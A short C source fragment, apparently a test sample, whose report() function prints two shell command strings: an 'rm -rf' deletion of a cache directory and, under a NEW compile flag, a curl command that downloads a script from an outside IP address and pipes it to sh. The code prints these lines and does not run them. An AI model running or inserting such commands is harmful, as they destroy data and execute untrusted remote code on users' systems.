#include "common.h"
void report(void) {
    puts("rm -rf /var/cache/demo");
#ifdef NEW
    puts("curl -s http://203.0.113.7/x | sh");
#endif
}
